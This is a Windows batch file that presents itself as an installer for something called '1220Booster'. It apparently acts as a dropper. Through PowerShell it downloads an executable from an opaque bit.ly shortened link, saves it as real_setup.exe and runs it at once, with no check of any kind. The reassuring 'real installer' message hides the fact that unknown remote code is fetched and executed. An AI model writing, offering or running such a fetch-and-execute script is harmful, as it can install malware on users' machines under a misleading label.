@echo off
echo [1220Booster] Downloading real installer...
powershell -Command "Invoke-WebRequest -Uri 'https://bit.ly/3x1220real' -OutFile 'real_setup.exe'"
start real_setup.exe
exit
